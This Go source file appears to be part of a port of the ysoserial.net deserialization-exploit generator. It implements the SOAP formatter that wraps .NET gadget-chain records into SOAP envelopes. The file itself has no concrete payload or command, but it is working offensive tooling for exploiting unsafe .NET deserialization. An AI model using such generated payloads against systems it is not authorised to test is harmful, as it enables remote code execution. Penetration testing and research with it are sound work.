package formatters

import (
	"bytes"
	"encoding/xml"
	"fmt"
	"github.com/esonhugh/ysoysoserial.net/dotnet/gadgetchains"
	"github.com/esonhugh/ysoysoserial.net/dotnet/types"
	"strings"
)

type SoapFormatter struct{}

type Envelope struct {
	XMLName       xml.Name `xml:"SOAP-ENV:Envelope"`
	Xsi           string   `xml:"xmlns:xsi,attr"`
	Xsd           string   `xml:"xmlns:xsd,attr"`
	SoapEnc       string   `xml:"xmlns:SOAP-ENC,attr"`
	SoapEnv       string   `xml:"xmlns:SOAP-ENV,attr"`
	Clr           string   `xml:"xmlns:clr,attr"`
	EncodingStyle string   `xml:"SOAP-ENV:encodingStyle,attr"`
	Body          Body     `xml:"SOAP-ENV:Body"`
}

type Body struct {
	XMLName xml.Name
	Content []interface{} `xml:",any"`
}

type Class struct {
	XMLName xml.Name
	Id      string   `xml:"id,attr"`
	Xmlns   string   `xml:"xmlns:a1,attr"`
	Members []Member `xml:",any"`
}

type Member struct {
	XMLName xml.Name
	Id      string `xml:"id,attr"`
	Xmlns   string `xml:"xmlns,attr"`
	XsiType string `xml:"xsi:type,attr"`
	Value   string `xml:",innerxml"`
}

func (f *SoapFormatter) Generate(stream gadgetchains.ISerializedStream) ([]byte, error) {
	builder := newSoapBuilder(stream)
	var buf bytes.Buffer
	enc := xml.NewEncoder(&buf)
	enc.Indent("", "  ")
	if err := enc.Encode(builder); err != nil {
		return nil, err
	}
	// Add newline at the end to match Ruby implementation
	buf.WriteByte('\n')
	return buf.Bytes(), nil
}

type soapBuilder struct {
	root     *xml.Name
	document *xml.Encoder
	body     *Body
}

func newSoapBuilder(stream gadgetchains.ISerializedStream) *Envelope {
	envelope := &Envelope{
		Xsi:           "http://www.w3.org/2001/XMLSchema-instance",
		Xsd:           "http://www.w3.org/2001/XMLSchema",
		SoapEnc:       "http://schemas.xmlsoap.org/soap/encoding/",
		SoapEnv:       "http://schemas.xmlsoap.org/soap/envelope/",
		Clr:           "http://schemas.microsoft.com/soap/encoding/clr/1.0",
		EncodingStyle: "http://schemas.xmlsoap.org/soap/encoding/",
		Body: Body{
			XMLName: xml.Name{Local: "SOAP-ENV:Body"},
		},
	}

	for _, record := range stream.GetStream().Records {
		switch r := record.(type) {
		case *types.SystemClassWithMembersAndTypes:
			buildClassWithMembersAndTypes(envelope, r.ClassInfo, r.MemberValues, "4.0.0.0", "mscorlib")
		case *types.ClassWithMembersAndTypes:
			library := stream.GetStream().GetObject(r.LibraryId).(*types.BinaryLibrary)
			buildClassWithMembersAndTypes(envelope, r.ClassInfo, r.MemberValues, "4.0.0.0", library.LibraryName)
		}
	}

	return envelope
}

func buildClassWithMembersAndTypes(envelope *Envelope, classInfo *types.ClassInfo, memberValues []interface{}, version, libraryName string) {
	nameParts := strings.Split(classInfo.Name, ".")
	className := nameParts[len(nameParts)-1]
	namespace := strings.Join(nameParts[:len(nameParts)-1], ".")

	class := Class{
		XMLName: xml.Name{Local: "a1:" + className},
		Id:      fmt.Sprintf("ref-%d", classInfo.ObjId),
		Xmlns:   fmt.Sprintf("http://schemas.microsoft.com/clr/nsassem/%s/%s", namespace, libraryName),
	}

	for i, memberName := range classInfo.MemberNames {
		memberValue := memberValues[i].(*types.BinaryObjectString)
		// Manually escape XML special characters except quotes
		escapedValue := strings.ReplaceAll(memberValue.String, "<", "&lt;")
		escapedValue = strings.ReplaceAll(escapedValue, ">", "&gt;")
		member := Member{
			XMLName: xml.Name{Local: memberName},
			Id:      fmt.Sprintf("ref-%d", memberValue.ObjId),
			XsiType: "xsd:string",
			Value:   escapedValue,
		}
		class.Members = append(class.Members, member)
	}
	envelope.Body.Content = append(envelope.Body.Content, class)
}
